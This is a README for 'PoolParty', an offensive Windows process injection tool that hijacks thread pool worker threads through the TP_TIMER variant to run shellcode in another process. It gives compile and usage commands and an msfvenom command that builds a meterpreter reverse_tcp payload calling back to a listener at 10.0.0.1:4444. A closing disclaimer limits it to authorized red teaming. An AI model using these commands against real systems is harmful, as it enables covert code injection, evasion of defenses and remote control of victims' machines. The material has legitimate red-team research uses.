```markdown
# PoolParty - Thread Pool Injection (Black Hat)

Windows process injection via `TP_TIMER` variant.  
Hijacks legitimate worker threads to execute shellcode without `CreateRemoteThread`.

## Compilation

**Visual Studio (x64 Release)**
```cmd
cl /O2 /std:c++17 PoolParty.cpp /Fe:PoolParty.exe /link ntdll.lib
```

Usage

```cmd
PoolParty.exe <PID> <shellcode.bin>
```

Example:

```cmd
PoolParty.exe 1234 beacon.bin
```

Shellcode Format

Raw binary (.bin) – no headers.
Generate with msfvenom:

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f raw -o payload.bin
```

Requirements

· Administrator privileges
· Target process must use Windows Thread Pools (most GUI apps, svchost, etc.)

Disclaimer

For authorized red teaming and research only.
Unauthorized use is illegal.

```
